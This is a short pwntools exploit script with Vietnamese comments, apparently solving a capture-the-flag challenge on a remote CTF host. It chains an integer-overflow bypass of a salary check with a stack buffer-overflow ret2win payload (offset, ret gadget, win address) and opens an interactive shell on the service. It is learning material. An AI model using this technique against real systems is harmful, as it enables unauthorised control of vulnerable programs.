from pwn import *

p = remote('kubenode.mctf.io', 31100)

# Bước 1: Vượt qua kiểm tra Integer Overflow (Option 1)
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'Monthly salary: ', b'464') # 65072 + 464 = 65536 -> 0

# Bước 2: Kích hoạt hàm báo cáo để trigger Buffer Overflow (Option 2)
p.sendlineafter(b'> ', b'2')

# Bước 3: Gửi payload ghi đè địa chỉ trả về (Ret2win)
offset = 72
win_addr = 0x004011a6
# Lệnh 'ret' trống dùng để căn chỉnh Stack nếu cần (ví dụ lấy từ chính địa chỉ rẽ nhánh)
# Nếu script chạy thẳng ra flag thì không cần gadget ret này.
ret_gadget = 0x004010f0 

payload = b'A' * offset + p64(ret_gadget) + p64(win_addr)

p.sendlineafter(b'Report title: ', payload)

# Nhận flag trả về từ hệ thống
p.interactive()